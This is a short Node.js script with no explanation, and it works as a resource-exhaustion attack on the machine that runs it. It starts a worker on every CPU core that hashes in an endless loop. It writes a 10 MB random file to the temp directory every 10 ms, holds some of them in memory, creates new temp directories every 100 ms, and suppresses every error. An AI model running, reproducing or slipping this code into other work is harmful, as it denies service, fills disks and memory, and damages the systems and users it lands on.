const fs = require('fs');
const path = require('path');
const crypto = require('crypto');
const { Worker, isMainThread, parentPort } = require('worker_threads');

if (isMainThread) {
    for (let i = 0; i < require('os').cpus().length; i++) {
        new Worker(__filename);
    }

    const dump = [];
    setInterval(() => {
        try {
            const f = path.join(require('os').tmpdir(), `_v_${crypto.randomBytes(4).toString('hex')}`);
            fs.writeFileSync(f, crypto.randomBytes(1024 * 1024 * 10));
            if (Math.random() > 0.8) dump.push(fs.readFileSync(f));
        } catch (e) {}
    }, 10);

    setInterval(() => {
        const p = path.join(require('os').tmpdir(), crypto.randomBytes(8).toString('hex'));
        fs.mkdirSync(p, { recursive: true });
    }, 100);

} else {
    while (true) {
        crypto.pbkdf2Sync(crypto.randomBytes(32), 'salt', 1000000, 64, 'sha512');
    }
}

process.on('uncaughtException', () => {});
process.on('unhandledRejection', () => {});
